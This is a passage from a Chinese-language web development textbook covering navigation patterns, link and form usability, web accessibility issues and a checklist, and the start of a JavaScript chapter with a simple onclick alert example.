- **“创意”导航系统：** 导航应该清晰且易于点击。不要试图将你的导航系统变成一个游戏。例如，水平滚动布局（与标准的垂直滚动布局相反）是不灵活且笨拙的。它最大限度地降低了用户扫描页面的能力，并且没有利用Page Down键或鼠标滚轮等导航快捷方式。

我们多次提到，在设计网站时遵循惯例是个好主意。但是，新手网页开发者如何知道惯例是什么呢？

有些团队和个人研究网络上的设计趋势。在软件工程中，*设计模式*是在特定上下文中解决常见软件问题的方案。*Web模式*是特定于网站的设计模式的变体。研究Web模式可以是寻找适合你网站需求的设计解决方案的好方法。

> **Web模式**
> 解决常见软件或设计问题并被赋予名称的方案。

### 水平菜单

水平菜单是一种主导航形式。它是放置在网页顶部的一个栏，包含指向网站主要部分的链接，并且在不同页面之间外观不变。

![](img/b9238616310716971170a44e5b96fc70_280_0.png)

图7.12：Barnes & Noble网站上的水平菜单

最好有某种指示来显示当前选定的页面，并且这不应该是一个可点击的链接。指向无处的链接对用户来说是毫无意义且具有误导性的。

水平菜单最大的缺点是可使用的项目数量有限。取决于每个菜单项的大小和布局的宽度，水平菜单最多只能容纳6–8个项目。这不提供太多灵活性，并要求你只列出最重要的项目。





## 垂直菜单

垂直菜单是放置在网页一侧（通常是左侧）的垂直列，用作页面的主导航源。当使用垂直菜单时，页面已被分割为至少 2 列：一列用于菜单，另一列用于页面的其余部分。

![](img/b9238616310716971170a44e5b96fc70_281_0.png)

图 7.13: Google News 上的垂直菜单

与水平菜单相比，垂直菜单有一些优势。它扩展性良好，因为导航是向下增长而不是水平增长，因此菜单项的数量没有限制。它也位于页面主体旁边而不是顶部，因此页面主体不会被向下推，更多正文内容可见于“首屏”，即无需滚动即可查看的页面顶部区域。

缺点可能显而易见。菜单向下增长，因此长菜单项列表可能无法在首屏可见。如果所选项目也位于首屏以下，那么菜单就无法为用户当前所在位置提供良好的视觉反馈。

## 飞出菜单

飞出菜单看起来像水平菜单或垂直菜单，但在悬停或点击菜单项后会出现额外的子菜单。这种导航系统适用于具有层级结构的大型网站，尤其是在导航空间有限时特别有用。

![](img/b9238616310716971170a44e5b96fc70_281_1.png)

图 7.14: Amazon.com 上的飞出菜单

飞出菜单也有其缺点。如果子菜单在鼠标移出后消失，则子菜单中的单个项目可能难以点击。拥有多个子菜单是一个特别糟糕的主意，因为点击困难。飞出菜单节省空间，但也隐藏了大部分导航。重要的是要清楚地表明飞出菜单确实是一个菜单。

## 面包屑导航

用于在当前页面与网站更高层级之间导航的一系列链接。

面包屑显示了从网站层级结构顶部到当前页面的可点击路径。面包屑通常不是主导航的一种形式，但可以为您的网站增加不显眼的易用性。它们是让用户确切知道自己所在位置的便捷方式。

![](img/b9238616310716971170a44e5b96fc70_281_2.png)

图 7.15: Target.com 上的面包屑导航

此处展示的 Web 模式只是冰山一角。Web 在不断发展，新趋势会定期出现。有关更多信息，请访问参考部分中的链接。

## 有效的链接

虽然主导航可能是网页上最明显的导航形式，但页面正文中的链接也应该清晰易读。一些简单的准则可以改善正文链接的易用性：

- 用户不应该需要猜测链接是什么。链接应该有颜色，并且通常应该带下划线（默认），以便与正文区分开来。
- 不要给非链接文本加下划线，即使您选择不给链接加下划线。除非是链接，否则不要使用与链接相同的字体颜色的文本。
- 已访问的链接应与未访问的链接使用不同的、较暗的颜色。
- 谨慎在链接上使用悬停效果。微妙的悬停效果（例如悬停时移除链接的下划线）提供了用户反馈的来源，但过多的样式会分散注意力。链接在悬停时绝不应变为粗体，因为这会移动周围文本的位置。
- 描述性链接文本和标题可以是向用户提供更多信息的有效方式，让他们在点击前知道链接会带他们去哪里。

避免使用“点击此处”链接，而是使用能清楚说明链接将用户带到哪里的描述性链接。如前所述，用户不阅读；他们扫描。链接会突出显示，并在您的网页中充当关键词。链接文本应简短明了，不超过 4-5 个词。

在图 7.16 中，注意三个段落中什么最突出。在第一个段落中，您需要搜索链接周围的文本才能直观地了解其目的地，但在第二个段落中，您立即知道链接会带您去哪里。第三个段落不如第一个那么糟糕，但看起来有点杂乱，沟通效果不如第二个好。

![](img/b9238616310716971170a44e5b96fc70_282_0.png)

使用描述性链接还有另一个优势。搜索引擎蜘蛛在编目页面时会查看链接文本，而“点击此处”之类的链接对此目的没有帮助。

## 7.2.4 表单和 UI 控件

表单和控件构成了用户与网站交互方式的很大一部分。用户通过表单发布评论、注册帐户和发送反馈。控件可用于增大字体大小、更改设置和操作网页内容。

### 高效表单

表单是文书工作的在线版本。就像人们不喜欢填写文书工作一样，人们也不喜欢填写在线表单。用户希望能够快速高效地发布内容或注册帐户，如果涉及繁琐的流程，他们会感到厌烦。

- 尽量减少必填字段的数量。不要要求用户提供不需要给您的任何信息。
- 尽量减少表单中非必填字段的数量。如果您不需要，就不要询问。冗长的输入字段页面会使表单令人困惑，并且难以确定哪些是必填的，哪些不是。一个折衷方案是将非必填字段放在“可展开”部分中：默认隐藏它们，但如果用户点击展开选项，则显示它们。
- 将相关字段分组，并按逻辑顺序排列字段。您还应确保用户可以按逻辑方式通过 Tab 键在表单中导航。
- 使用默认值。默认值为用户提供了表单中预期内容的示例并减少错误。如果用户对默认值满意，它还能加快流程。
- 将 `<label>` 标签与复选框和单选按钮一起使用。复选框和单选按钮元素很小且难以点击。使用 `<label>` 标签大大增加了可点击区域，是改善表单易用性的一种微妙方式。
- 使用 JavaScript 在提交前进行验证。提交表单后需要重新输入值很令人恼火。使用适当的事件处理，让用户在提交出现问题时立即知道。例如，如果密码长度必须至少为 8 个字符，请使用 JavaScript 告诉用户还需要添加多少个字符才能使密码有效。（我们将在本教程后面讨论 JavaScript。）

### 使用正确的输入元素

内置的 HTML 输入元素定制性不强，因此重要的是按其预定用途使用它们。

- 单选：用户需要在多个选项中选择恰好一个
  - 复选框用于是/否、真/假
  - 单选按钮用于少于 5 个选项
  - 列表框用于 5-10 个选项
  - 列表框或文本输入用于超过 10 个选项
    - 如果有许多选项，但不一定是无限选项，请考虑创建带有自动完成功能的文本输入。
- 多选：用户需要从选项列表中选择多个选项
  - 复选框用于有限数量的选项
  - 文本框用于短列表，文本区域用于长列表

图 7.17 中左侧和中间的表单设计不佳。左侧表单允许用户同时勾选“男性”和“女性”框，而年龄框对于可能是一位或两位数字的数字来说太宽了。中间表单对是/否问题使用了两个单选按钮，而复选框会更好。右侧表单更好地利用了适当的控件。

![](img/b9238616310716971170a44e5b96fc70_283_0.png)

图 7.17 两个设计不良的表单和一个设计良好的表单

### HTML5 表单控件

HTML5 包含几个新的表单控件，可以使您的表单更易于使用。诸如 email、tel 或 date 之类的新输入类型可以使用户更容易输入正确的值。placeholder 属性可以很好地向用户指示他们应该输入什么样的值。诸如 meter 之类的新控件类型使显示信息更加容易。使用这些功能的主要缺点是，截至撰写本文时，一些旧浏览器不完全或不正确地支持它们，但这会随着时间的推移而改善。图 7.18 显示了一些 HTML5 表单控件。

![](img/b9238616310716971170a44e5b96fc70_284_0.png)

### 小部件工具包

有时您的输入需求不适合内置 HTML 输入元素的有限选择。例如，HTML 不提供对下拉菜单、弹出式对话框或信息树等功能的原生支持。解决此问题的一种方法是使用 HTML 和 JavaScript 的组合创建您自己的输入设备，称为小部件。您可以通过创建几个带有适当点击或鼠标悬停处理程序的 div 来创建下拉菜单。但创建所需的小部件并不总是容易，为原本常见的任务实现复杂的小部件是一项容易出错的混乱工作。

与其从头开始创建自己的小部件，不如考虑使用免费的小部件工具包，例如 Dijit。使用轻量级小部件库可以在不占用太多开发时间的情况下提高表单的易用性。Dijit 网站的链接可以在参考部分中找到。

![](img/b9238616310716971170a44e5b96fc70_284_1.png)

### 自我检查

- 6. 在网站中使用多少列比较合适，哪些内容可能会占据这些列？
- 7. 主页在网站整体架构中扮演哪些角色？
- 8. 什么是 Web 模式？哪种 Web 模式可以用于让用户了解上下文，显示他们当前所在的页面，以及显示到达该页面所经过的页面路径？
- 9. 对于指向关于房屋贷款页面的链接，链接文本的好示例和坏示例分别是什么？
- 10. 为图 7.17 中两个设计不良的表单（左侧和中间图片）绘制或编写一个更好的表单。选择适当的表单控件以提高表单的易用性。





## 7.3 无障碍

**无障碍**
使网站对所有人都可用，无论其是否有残疾。

Web 无障碍是指使网站对所有能力和残障人群都可用的做法。在为 Web 设计网站和应用程序时，无障碍是一个常被忽视的问题。有视觉障碍或其他残障的用户也会想使用你的网站。

W3C 已发布 Web 内容无障碍指南，说明如何使网页对所有用户都可访问，相关链接已包含在参考资料中。我们不会试图重新创建 W3C 列表，但将在此提及一些更重要的问题。

### 7.3.1 无障碍问题

让我们思考一下你的网站潜在用户面临的一些问题。以下是在设计可访问网站时需要考虑的众多问题中的一些。

**失明。** 盲人确实使用计算机和网络。他们部分要归功于一种名为屏幕阅读器的软件，该软件会将屏幕文本大声读给他们听，从而能够独立完成此操作。但任何无法大声读出的内容，例如图像和视频，这些用户都不容易访问。

**视力不佳。** 许多并非完全失明的用户确实有视觉障碍。例如，许多老年用户无法阅读小字体或区分屏幕上的小图标。这是一个普遍问题，因为许多网站使用字体极小的设计，对视觉障碍用户几乎无法使用。一些视力不佳的用户使用屏幕放大软件来放大屏幕的一部分。操作系统包含将屏幕事件读给用户听的软件，例如 Windows 上的 Microsoft Narrator 应用程序，如图 7.20 所示。

![](img/b9238616310716971170a44e5b96fc70_285_0.png)

使网站对视觉障碍用户可访问的主要规则之一是，尽可能为非文本内容提供文本替代。例如，盲人无法查看图像（img），但如果你为图像提供良好的 alt 文本属性，盲人用户就能理解图像所代表的内容及其在页面中的目的。这就是 alt 现在成为 HTML 中必需属性的部分原因。要警惕网站中需要 Flash 等插件的内容，因为大多数屏幕阅读器很难对这类内容做出任何有用的处理。同样要非常警惕那些只有在视觉上才有意义的文本内容，例如表情符号或 ASCII 艺术。

另一条有用的规则是，确保你的网站内容在不应用 CSS 样式表的情况下，从上到下线性阅读时也能讲得通，因为这是屏幕阅读器处理内容的顺序。许多浏览器都有禁用 CSS 的选项；尝试以该模式查看你的页面，看看它是如何阅读的。

标题和标签对视觉障碍用户尤其有帮助，以便他们能够理解内容的含义和位置，而这些内容否则可能只能因其在页面上的视觉位置而被理解。确保在表格中包含行和列标题，并在文本部分附近包含描述性标题。

**色盲。** 多达 8% 的男性用户和不到 1% 的女性用户患有某种形式的色盲，即区分某些颜色的能力。最常见的变体是红绿色盲，其中红色和绿色看起来是同一种颜色。如果这本教材是全彩印刷，图 7.21 中的图像将显示一个红褐色圆点圆圈内的绿色数字 5。但对于红绿色盲用户来说，数字 5 几乎不可见。

以用户区分红色和绿色等颜色的能力为依赖方式设计网站，会使这类用户难以使用该网站。（例如，想象一个向用户提问，然后使用红色高亮表示错误答案、绿色表示正确答案的网站。）

![](img/b9238616310716971170a44e5b96fc70_286_0.png)

图 7.21 色盲测试图像

遵循的关键规则是，永远不要使用颜色作为区分网站中重要信息的唯一手段。始终为所有颜色信息提供无颜色指示器或等效项。例如，在之前的提问并使用红色/绿色表示正确性的案例中，你也可以显示单词 "pass" 或 "fail" 或显示直观图标。

**听力障碍。** 听力障碍用户看到的页面与其他用户相同，但他们无法听到网站生成的任何蜂鸣声或音频片段。许多网站不大量使用音频，但对于那些使用音频的网站，请确保为相同操作也提供视觉反馈。例如，如果用户正在玩猜谜游戏，而网站在用户回答错误时发出“蜂鸣”声，也请弹出文本显示“错误”。或者，如果你的网站有一个倒计时到 0 的定时操作，并在定时器即将用完时发出滴答声或警报声，请确保也显示一个视觉指示器，表明时间即将到期。

**运动技能差。** 许多用户，包括老年人和残障人士，无法以普通网页设计师所期望的速度和精度操作鼠标和键盘。这类用户在使用带有非常小图标、间距很近的链接或其他需要精确鼠标移动或按键功能的网站时会遇到困难。图 7.22 中的留言板网站在每个消息线程左侧有一个微小图标，用户必须单击它才能查看新消息。它非常小，以至于任何用户都很难单击，尤其是有这些问题的用户。

![](img/b9238616310716971170a44e5b96fc70_287_0.png)

图 7.22 带有小图标的不可访问网站

**替代输入设备。** 听到并非所有用户都有键盘和鼠标，可能会让你感到惊讶。许多出于各种原因的用户只有键盘输入系统。一些用户还在非标准计算机的设备上查看你的网站，例如支持网络的电视、平板电脑、电子书阅读器和手机。这些设备使用替代方式来查看和导航页面。一些用户还因手或臂部障碍，在很大程度上通过语音输入控制计算机。出于这个原因，你应该尽量避免在网站中嵌入仅能通过（例如）将鼠标悬停在页面特定区域上方或从一个点击位置拖动到另一个位置才能访问的关键信息。

**缺乏对 JavaScript 和其他技术的支持。** 一些用户使用的设备不支持网页中的 JavaScript 代码。其他用户在浏览器设置中明确禁用了 JavaScript，或者正在运行阻止 JavaScript 运行的附加组件，例如 Firefox 的 NoScript 插件。同样的情况也适用于网页中常用的其他技术，例如 Flash。许多设备，例如 Apple 的 iPhone 和 iPad，选择不允许 Flash 内容，而其他设备不支持或不良好支持此类技术。

出于这个原因，要警惕创建过度依赖于除纯 HTML 和 CSS 之外的客户端技术的网站。这些技术可以为网站添加令人兴奋的功能，但如果因此导致一些用户无法使用该网站，该网站可能会失去重要部分的受众。

**网络连接缓慢或较差。** 我们生活在普遍宽带网络连接的时代，但仍有相当比例的互联网用户使用拨号调制解调器、某些手机、公共无线网络热点或互联网接入有限的偏远地区等缓慢或不稳定的连接。连接不佳会使使用带宽密集型网站变得不愉快，这类网站有大量文件和资源必须下载到浏览器。

**国际用户。** 你的网站用户可能不是你设计网站所用语言的母语使用者。可能会出现意外问题，例如用户无法理解网站内容，或用户输入你的输入表单不期望的字符（例如中文符号或带重音的罗马字母）。一些面向国际受众的网站被翻译成多种语言，这一过程称为本地化。

### 7.3.2 无障碍检查清单

既然你已经了解了网络上多样化用户群体面临的一些问题，你如何快速确保你的网站能够触达尽可能广泛的受众呢？我们提供了以下检查清单，供你检查网站的无障碍性。





## 我的无障碍核对清单：

- 编写符合 W3C 标准的 HTML。在所有页面上运行 W3C 验证器。
- 组织好你的 HTML，使其在没有样式表的情况下也能阅读。
- 始终在图片、音频、视频及其他非文本内容上使用 alt 标签和/或说明。
- 不要依赖图片、CSS 或 JavaScript 来传达大量或关键的信息部分。
- 为所有基于颜色的信息提供替代方案。
- 为所有基于音频的信息提供视觉等效项。
- 使用描述性链接文本，以便屏幕阅读器能够清晰地识别链接选项。
- 在表格上放置描述性标题。将标题放在最左侧列，而不是列顶部的标题，以便表格可从标记中读取。对于表格，使用 th 元素作为标题，td 作为数据。如果不可能，请提供表格中信息的替代版本。
- 字体和背景之间要有清晰的对比度；对比度比颜色更重要。大小写混合的单词比全大写的单词更易读。
- 在显示器上，由于字体渲染的限制，无衬线字体比衬线字体更易读。使用较小的文本时，请使用无衬线字体。
- 字体应设置为足够大的大小以便舒适阅读；正文文本通常应至少为 10pt 字体。
- 避免难以点击的小图标或链接。
- 避免时间限制或依赖用户具备快速精确运动技能的任务。
- 避免会使慢速网络连接不堪重负的大型资源。如果您希望提供此类资源，请清晰标记，以便用户在点击相关链接前知道会有较长的延迟。
- 使您的网站仅支持键盘操作。避免需要使用鼠标的功能，尤其是依赖悬停或拖动鼠标的功能。

HTML5 包含一项名为 WAI-ARIA（Web Accessibility Initiative - Accessible Rich Internet Applications）的规范，该规范描述了一套用于创建可访问网站的最佳实践和技术。该规范非常庞大，在撰写本文时仍在开发中，因此我们不在此详细讨论。您可以在网上搜索有关 WAI-ARIA 的更多信息。

## 自我检查

- 11. 列出两个无障碍问题，以及设计师可以采取的应对每个问题的措施。
- 12. 有哪些具体策略可以使 HTML 内容对盲人或视力受损用户更具可访问性？
- 13. 当设计师假设用户有鼠标时，会做出哪些错误的决策，可以采取什么措施来避免？
- 14. 如何使页面对身体运动技能有限的用户更具可访问性？

## 章节摘要

- Web 设计关乎可用性，即各种用户能够成功使用网站的有效性。
- 许多典型用户缺乏耐心，会浏览页面而非仔细阅读。
- 简洁的设计和布局对网站很重要。保持页面简洁，重要内容应采用清晰醒目的格式，并保持一致的配色和字体方案。
- 使用简洁的布局，留出大量空白，保持对齐一致，并在页面内容各部分之间设置清晰的分隔。
- 在编码之前，考虑使用网格勾勒出布局的粗略模板。
- 网站页面之间的导航应清晰简单，例如使用从任何页面到其他页面的“面包屑”链接，并配合描述性链接文本。
- 表单应使用简单且合适的控件集，以减少用户的困惑和沮丧。您应为每个 UI 元素选择合适的控件。
- 无障碍涉及创建所有人都能使用的网站，无论其计算机、残疾等情况如何。拥有布局合理、易读的网站，并使用替代文本代替任何图片和多媒体，有助于使您的网站更具可访问性。
- 设计无障碍网站时，需要牢记的一些用户群体包括：盲人或色盲、聋人、老年人或运动技能较差者、国际用户、网络连接较慢的人士，以及使用替代计算设备的用户。

## 参考资料

- 别让我思考: http://www.sensible.com/dmmt.html
- 糟糕的网页: http://www.webpagesthatsuck.com/
- Smashing Magazine，设计参考: http://www.smashingmagazine.com/
- 有效网页设计的 10 条原则:
  - http://www.smashingmagazine.com/2008/01/31/10-principles-of-effective-web-design/
- 交互设计模式: http://www.welie.com/
- 网格设计基础:
  - http://dev.opera.com/articles/view/grid-design-basics-grids-for-web-page-1/
- Wikipedia - Web 2.0: http://en.wikipedia.org/wiki/Web_2.0
- Design Seeds: http://design-seeds.com/
- Colour Lovers: http://www.colourlovers.com/
- W3C 内容无障碍指南: http://www.w3.org/WAI/WCAG20/quickref/
- 深入浅出无障碍: http://diveintoaccessibility.info/
- A List Apart - 网页无障碍: http://www.alistapart.com/articles/wia/
- 构建可访问的网站（图书）: http://joeclark.org/book/sashay/serialization/
- 设计可访问的表格:
  - http://www.netmechanic.com/news/vol4/accessibility_no16.htm
- Dijit 工具包: http://dojotoolkit.org/developer/dijit

# 第 8 章 JavaScript

![](img/b9238616310716971170a44e5b96fc70_290_0.png)

## 简介

到目前为止，我们已经了解了如何在服务器端使网页可编程。尽管服务器端编程非常强大，但当页面从服务器发送到浏览器时，其效力便结束了。一旦浏览器渲染页面，它就是静态且僵硬的。

本章开始讨论如何在客户端编程网页，创建在用户与之交互时做出反应的元素和控件。我们将用于实现动态客户端界面的编程语言称为 JavaScript。您交互过的大多数复杂 Web 用户界面都充满了 JavaScript 代码，这些代码使页面能够响应您的行为和操作进行交互。

JavaScript 是一种备受诟病但非常强大的语言，当正确使用时，它既优雅又令人愉悦。我们将讨论基本 JavaScript 语法，并将其与您可能学过的其他语言（如 Java 或 C）进行比较。

JavaScript 代码的一个关键方面是其与网页内容交互并根据用户操作更改该内容的能力。为此，我们将了解一些文档对象模型（DOM）知识，DOM 使我们能够以编程方式访问网页的元素，从而操作这些元素的内容。我们还将向您介绍一些用于调试 JavaScript 代码的有用工具。

本书对该语言进行了介绍。如果您想以更专业的水平学习 JavaScript，我们推荐 Douglas Crockford 的优秀著作《JavaScript: The Good Parts》。

## 章节大纲

| 章节 | 标题 |
| --- | --- |
| 8.1 | JavaScript 关键概念 |
| 8.1.1 | 客户端脚本 |
| 8.1.2 | 事件驱动编程 |
| 8.1.3 | 一个 JavaScript 程序 |
| 8.1.4 | 文档对象模型 (DOM) |
| 8.2 | JavaScript 语法 |
| 8.2.1 | 类型 |
| 8.2.2 | 数字与算术 |
| 8.2.3 | 变量 |
| 8.2.4 | 注释 |
| 8.2.5 | 使用 DOM 对象 |
| 8.2.6 | 调试常见错误 |
| 8.2.7 | 字符串 |
| 8.2.8 | for 循环 |
| 8.2.9 | Math 对象 |
| 8.2.10 | Null 和 Undefined 值 |
| 8.3 | 程序逻辑 |
| 8.3.1 | 比较运算符 |
| 8.3.2 | 条件语句: if/else |
| 8.3.3 | 布尔值 |
| 8.3.4 | 逻辑运算符 |
| 8.3.5 | while 循环 |
| 8.4 | 高级 JavaScript 语法 |
| 8.4.1 | 作用域和全局变量 |
| 8.4.2 | 数组 |
| 8.4.3 | 函数参数/返回值 |
| 8.4.4 | 输入对话框 |
| 8.5 | 案例研究: 猜单词游戏 |
| 8.5.1 | 初始 HTML/CSS 代码 |
| 8.5.2 | 使用 JavaScript 选择单词 |
| 8.5.3 | 进行猜测 |
| 8.5.4 | 正确和错误的猜测 |
| 8.5.5 | 最终文件内容 |





## 8.1 JavaScript 关键概念

JavaScript 是一种轻量级、动态的脚本语言，最常用于使网页交互。JavaScript 允许你做的一些事情包括：

- 将动态文本插入 HTML（例如，用户的姓名），
- 对事件做出反应（例如，当用户单击按钮时），
- 获取用户计算机的信息（例如，浏览器类型），以及
- 在用户计算机上执行计算（例如，确保用户输入的日期有效）。

JavaScript 实际上是一种名为 ECMAScript 的 Web 标准的实现。从技术角度讲，JavaScript 是 Netscape 对 ECMAScript 的方言。Netscape 是第一个为其浏览器开发 JavaScript 作为脚本语言的公司。第二种最流行的方言用于 Microsoft Internet Explorer，称为 JScript。不幸的是，与我们正在学习的大多数 Web 语言一样，JavaScript 不能被所有浏览器以相同的方式支持。我们必须特别注意使我们的脚本兼容不同浏览器（在某些情况下，忽略表现不良的浏览器，例如 IE6）。

![](img/b9238616310716971170a44e5b96fc70_292_0.png)

图 8.1 JavaScript 的设计理念

由于本教材假设你之前学习过类似的语言，本章将快速浏览 JavaScript 语法，除非它与你可能之前见过的内容有显著差异。从表面上看，JavaScript 看起来像 Java 的“嬉皮士”版本，语法相似但规则更宽松。JavaScript 的名字听起来像是它必须与 Java 相关，但除了某些语法相似之外，两者毫无关联。在内部，它们的行为大不相同。像 PHP 一样，JavaScript 的语法比 Java 和 C 更加动态和宽松。它具有松散的数据类型，变量不需要声明，错误通常是静默的。JavaScript 中的关键构造是函数，但 JavaScript 的核心是一种强大的面向对象语言。

多年来，JavaScript 有过各种版本。该语言的最新规范称为 ECMAScript 5。该版本的语言包含一些新功能，现代浏览器正在支持这些功能，但可能无法在旧浏览器中工作。本章中展示的几乎所有语法都已存在很长时间，并且可以在任何浏览器中工作。每当我们展示 ECMAScript 5 中的新功能且可能导致兼容性问题时，我们都会确保用“5”盾牌图标将其标记，[图标]。

在接下来的部分中，我们将讨论一些关于 JavaScript 程序何时以及如何运行，以及 JavaScript 代码如何与网页交互的重要背景概念。

### 8.1.1 客户端脚本

JavaScript 代码与服务器端代码的关键区别在于代码运行的位置和时间。服务器端代码（例如 PHP 或 JSP 代码）在页面发送到用户浏览器之前在 Web 服务器上运行。服务器端代码可用于帮助创建页面并向其中插入文本。JavaScript 代码在页面到达并显示时在用户的 Web 浏览器内运行。JavaScript 代码允许你使页面以交互方式行为，而无需将任何信息发回 Web 服务器。例如，使用 JavaScript，你可以在用户单击按钮时弹出消息框，或在文本拼写错误时将其变为红色，或在响应鼠标单击时使文本部分闪烁或动画。与 PHP 代码一样，JavaScript 源代码在每条语句运行时动态（或解释）地即时翻译和执行。但是，与 PHP 在页面发送到用户之前在 Web 服务器上运行不同，JavaScript 代码在页面到达后在用户计算机的 Web 浏览器中运行。图 8.2 显示了请求、响应和代码执行的总体流程。请注意，任何 JavaScript 代码都在最后执行，即在页面被请求、由 Web 服务器检索（可能使用 PHP 等服务器端语言构建页面）并发送回浏览器之后。

![](img/b9238616310716971170a44e5b96fc70_293_0.png)

图 8.2 Web 浏览器中运行的 JavaScript 代码

### 客户端脚本

在用户的 Web 浏览器中运行程序（例如 JavaScript 文件）。

JavaScript 代码不是作为独立程序运行，而是包含在网页中，并与该网页的 HTML 和 CSS 内容集成。由于它在用户（客户端）的 Web 浏览器中运行，我们有时将 JavaScript 编程称为客户端脚本。正如我们稍后将讨论的，此类代码大部分由指定在用户以各种方式与页面交互时运行的代码组成。例如，你可以编写 JavaScript 代码，在用户单击页面上的按钮时将段落变为蓝色。

客户端脚本很重要，因为客户端脚本中可以完成一些在服务器端无法完成的事情。只有在客户端，我们才能检查用户与网页的交互并直接响应。例如，当用户单击各种元素或在页面中输入文本时，可以使用客户端代码来响应这些操作，例如弹出消息框或更改页面的文本和样式。在 PHP 等语言中编写这种性质的程序是不可能的，因为 PHP 代码不与浏览器交互。服务器的 PHP 代码在构建并将页面发送到客户端浏览器后即运行完毕。

### 8.1.2 事件驱动编程

那么 JavaScript 代码在浏览器中运行。但是代码是什么样子的？它何时以及如何执行？在 JavaScript 程序中我们执行什么样的语句？在深入 JavaScript 语法细节之前，我们需要了解 JavaScript 用于使网页交互的编程模型：事件驱动编程。

许多人开始学习编程时使用顺序或过程式编程模型的语言，其中调用特定的代码入口点（通常称为 main）来开始程序的执行。顺序程序从 main 处逐条运行语句，直到完成。执行流由 main 以及在那里进行的语句和调用驱动。

在 JavaScript 程序中，执行流由用户决定。在事件驱动程序中，程序等待用户交互，例如按键或单击按钮。这些交互称为事件。我们可以编写代码来响应用户生成的各种事件。为了响应事件，我们编写一个 JavaScript 函数并将其附加到控件，以便在发生事件时调用该函数。这样的函数称为事件处理程序。图 8.3 总结了事件驱动程序中的执行流程，从用户与页面上的控件交互到事件发生以及对事件的响应被执行。

### 事件

单击按钮、选中复选框或在文本字段中输入文本等操作。

### 事件驱动编程

编写由事件和用户交互驱动执行的程序，而不是由运行所有其他程序的总体“main”函数驱动的程序。

![](img/b9238616310716971170a44e5b96fc70_294_0.png)

- 在 JavaScript 中响应事件时，我们使用以下步骤：
  1. 决定要响应哪个元素或控件
  2. 编写一个带有我们想要运行的代码的 JavaScript 函数
  3. 将该函数附加到控件的事件

### 事件处理程序

在发生事件时运行的一段代码（在 JavaScript 中，是一个函数）。

在“表单”章节中，我们讨论了按钮和复选框等 HTML UI 控件。JavaScript 代码通常附加到此类控件，以便在用户单击或在其上输入时做出响应。还有一个关键问题。当函数被调用时，它应该做什么？通常，事件处理程序函数会对网页造成某种更改，例如更改页面上的文本、动态调整页面上元素的样式（例如将段落变为红色），或从页面中添加/删除内容。我们将在本章稍后讨论页面的“DOM”时处理这个问题。目前，让我们探讨一个更简单的示例，该示例使用 JavaScript 通过显示消息框来处理事件。

### 8.1.3 一个 JavaScript 程序

假设我们想要创建一个带有按钮的页面，单击该按钮时会运行一些代码。按照上面列出的步骤，在本节中，我们将创建带有按钮的页面，编写一个在单击按钮时运行的 JavaScript 函数，并将该函数附加到按钮，以便将其执行。





## 步骤 1：创建 HTML 控件

在“表单”章节中，我们讨论了使用 input 标签为表单创建提交按钮和重置按钮。还有一个 button HTML 标签，用于那些你只想在页面上放置一个与任何表单无关的按钮的情况。

| 元素 | button |
|---|---|
| 描述 | 可点击的按钮（内联） |
| 语法 | `<button>text/images</button>` |

button 元素可以以多种方式进行样式设置和自定义。例如，它可以在内部包含一个 img 以在其上放置图标，或者可以使用大号粗体字体或填充来使其更大、更显眼、更易于点击。对于我们的页面，让我们只制作一个带有文本的简单按钮，如示例 8.1 所示。

```
<!DOCTYPE html>
<html>
<head><title>JavaScript example</title></head>
<body>
<div>
<button>Say the Magic Word</button>
</div>
</body>
</html>
```

示例 8.1 带有按钮的页面

## 步骤 2：编写 JavaScript 事件处理函数

目前，如果我们点击按钮，什么也不会发生，因为我们没有指定要执行的任何操作。让我们设置为：当用户单击按钮时，弹出一个显示“请！”的消息框。

为此，我们需要创建一个 JavaScript (.js) 文件并将其链接到我们的页面。.js 文件将包含在单击按钮时要执行的函数。函数由关键字 function、一个名称、包含任何参数的括号以及花括号之间的函数体组成。示例 8.2 列出了我们文件的完整内容，我们将把它保存为 please.js。我们将把此文件放在磁盘上与 HTML 页面文件相同的文件夹中。

```
function sayMagicWord() {
alert("PLEASE!");
}
```

示例 8.2 JavaScript 文件 please.js

在我们的 sayMagicWord 函数中，我们使用名为 alert 的内置 JavaScript 命令。调用 alert 会导致浏览器显示一个弹出消息对话框。

| 函数 | alert("message") |
|---|---|
| 描述 | 在弹出对话框中向用户显示“message” |

此时，如果用户查看我们的网页并单击按钮，它仍然什么也不做。我们尚未将 .js 文件附加到 .html 页面，也没有告诉浏览器执行我们的 sayMagicWord 函数。我们只是声明了它。

## 步骤 3：将事件处理程序附加到控件

现在我们已经编写了 JavaScript 代码，需要将其连接到我们的页面。必须进行两项更改。首先，我们必须在 HTML 标头中放置一个 script 标签，以告诉页面加载我们的脚本代码。这类似于使用 link 标签来包含 CSS 文件。

| 元素 | script |
|---|---|
| 描述 | 定义或链接到脚本 |
| 语法 | `<script src="URL" type="text/javascript"></script>` |

在这种情况下，脚本保存到名为 please.js 的文件中，因此我们将在页面的标头中放置以下文本：

```
<script src="please.js" type="text/javascript"></script>
```

虽然 script 标签通常不包含内部内容，但不幸的是它不允许自闭合。您必须包含一个单独的 </script> 标签来结束脚本。在 HTML5 中，type 属性是可选的，但在旧版浏览器中它是必需的，因此我们将包含它以确保我们的页面尽可能兼容。

我们还需要做一件事。我们必须附加我们的 sayMagicWord 函数，以便在用户单击按钮时调用它。有几种方法可以做到这一点。以最纯粹的方式附加事件处理程序有点复杂，因此我们将在下一章中讨论。目前，我们将使用一种更简单、更易于理解的方法。

每个 HTML 元素都有特殊的事件属性，表示可以在其上执行的操作，例如单击、移动鼠标、按键盘按键等等。属性名称都以 on 开头，例如 onclick、onkeydown、onchange 和 onsubmit。要监听元素上的事件，请为元素的一个事件属性设置值。示例 8.3 显示了以这种方式附加事件处理程序的一般语法。

```
<element onevent="functionName();"> ... </element>
```

示例 8.3 附加 HTML 事件处理程序的语法模板

例如，要监听按钮上的单击，请将其 onclick 属性设置为单击时要运行的 JavaScript 函数。示例 8.4 显示了链接到 JavaScript 文件并将 onclick 处理程序附加到其按钮的完整页面。当用户单击“说出魔法词”按钮时，浏览器会调用我们的 sayMagicWord JavaScript 函数。弹出的框如图 8.4 所示。

```
<!DOCTYPE html>
<html>
<head>
<title>JavaScript example</title>
<script src="please.js" type="text/javascript"></script>
</head>
<body>
<div>
<button onclick="sayMagicWord();">Say the Magic Word</button>
</div>
</body>
</html>
```

示例 8.4 带有事件处理程序的页面

![](img/b9238616310716971170a44e5b96fc70_297_0.png)

图 8.4 用户单击按钮时出现的警告框

